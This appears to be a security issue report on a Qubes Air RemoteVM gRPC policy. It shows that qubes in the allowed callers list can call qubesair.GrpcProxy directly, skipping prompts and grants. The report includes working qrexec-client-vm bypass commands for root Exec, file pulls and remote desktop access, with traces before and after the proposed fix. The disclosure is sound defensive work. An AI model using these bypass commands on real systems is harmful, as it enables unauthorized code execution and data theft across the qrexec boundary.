# Title
grpc-policy: callers bypass RemoteVM policy and desktop grants [sec:mid]

# Body
Any local qube in the allowed callers list can bypass RemoteVM confirmation prompts, service grants, desktop grants, and zone tags by calling the relay transport service directly.

Security grounds: a compromised local qube in `remotevm.grpc.csr.allowed_callers` controls the target and service passed to `qrexec-client-vm` and crosses the dom0 qrexec boundary protecting RemoteVMs. This applies when an operator adds a non-console qube to `allowed_callers` and enables `Exec`, `FileCopy`, `StartApp`, or remote desktop (defaults list only `qubesair-console` with empty allowlists and `desktop_grants`). Shown: on Qubes OS 4.3.2 with shipped `v0.2.3` `relay-call` and `qubes-air-agent`, a caller ran `qubesair.Exec` without a prompt, pulled a file via `qubesair.FileCopy`, ran `Exec` on an untagged RemoteVM, and opened the remote Xpra socket via `qubesair.StreamDesktop` with empty `desktop_grants`.

Lines 160-165 of `salt/mgmt/remotevm/grpc-policy.sls` (`08470ce`) allow each caller and `@adminvm` to call `qubesair.GrpcProxy` directly on the relay. In Qubes OS R4.3, `qubes-core-qrexec` (`AllowResolution.execute()`) rewrites an authorized RemoteVM call to the relay internally without a second policy lookup, so these direct `allow` lines are unused by normal calls and let callers skip Section A. `qubes-air-agent` still refuses `UnlockData`, `RekeyData`, and bootstrap calls from a relay cert (`console-unlock` / `console-bootstrap` CN required), but permits `Exec`, `FileCopy`, `StartApp`, `StreamDesktop`, and `StreamTCP+*` for any relay cert.

```text
# Before (stock policy, exec_action=ask, desktop_grants=[]):
$ printf '["/usr/bin/id"]
' | qrexec-client-vm relay-vm qubesair.GrpcProxy+remote-dev1+qubesair.Exec
uid=0(root) gid=0(root) groups=0(root) ...
$ printf 'HELLO_XPRA_BYPASS
' | qrexec-client-vm relay-vm qubesair.GrpcProxy+remote-dev1+qubesair.StreamDesktop
XPRA_DESKTOP_SOCKET_REACHED_UID1000
# After (only 'qubesair.GrpcProxy * @anyvm @anyvm deny' kept): Request refused (exit 126)
```

Removing the direct `allow` lines in `grpc-policy.sls` (keeping only `qubesair.GrpcProxy * @anyvm @anyvm deny`) blocks all bypasses while keeping `Ping`, `ask`-approved `Exec`, `@adminvm` `GetAppmenus`, and all 141 `tests/` checks passing. Separately, `qubesair.ConnectTCP` (line 154) still exposes GUI ports on any RemoteVM when `desktop_grants` is empty, and `slchris/qubes-air` (`30-qubes-air.policy:68`) has the same issue for `qubesair.SSHProxy`.

Tested on Qubes OS 4.3.2 (`qubes-core-qrexec-dom0-4.3.15-1.fc41`); both `v0.2.3` agents ran on loopback inside the relay qube rather than on a remote Proxmox host. Full proof: <PROOF_URL>

<details><summary>Observed before, after, and reverted trace on Qubes OS 4.3.2 with shipped v0.2.3 binaries</summary>

```text
--- Before (stock policy, Section B allow present) ---
Legit remote-dev1 qubesair.Ping -> pong dev1 1797252662 (EXIT=0)
Direct GrpcProxy Exec (remote-dev1) -> uid=0(root) ... (EXIT=0)
Direct GrpcProxy FileCopy pull (remote-dev1) -> SECRET_FROM_DEV1_REMOTE_AGENT (EXIT=0)
Direct GrpcProxy Exec (untagged remote-secret2) -> uid=0(root) ... (EXIT=0)
Direct GrpcProxy StreamDesktop (remote-dev1, empty desktop_grants) -> XPRA_DESKTOP_SOCKET_REACHED_UID1000 (EXIT=0)
Direct GrpcProxy UnlockData -> bypassed dom0; agent refused: remote: DENIED: restricted to the console-unlock console identity (EXIT=1)
Direct GrpcProxy RekeyData -> bypassed dom0; agent refused: remote: DENIED: restricted to the console-unlock console identity (EXIT=1)

--- After (Section B allow removed; only qubesair.GrpcProxy * @anyvm @anyvm deny kept) ---
Legit remote-dev1 qubesair.Ping -> pong dev1 1797252667 (EXIT=0)
Legit ask-approved Exec (qrexec-policy-exec --assume-yes-for-ask) -> result=allow target=relay-vm (EXIT=0)
Legit dom0 GetAppmenus (qrexec-policy-exec) -> result=allow target=relay-vm (EXIT=0)
All direct GrpcProxy calls (Exec, FileCopy, secret2, StreamDesktop, UnlockData, RekeyData) -> Request refused (EXIT=126)

--- Reverted to stock policy ---
All four direct bypasses succeeded again (EXIT=0); UnlockData/RekeyData reached agent and returned DENIED (EXIT=1).
```

</details>

Written with AI assistance.
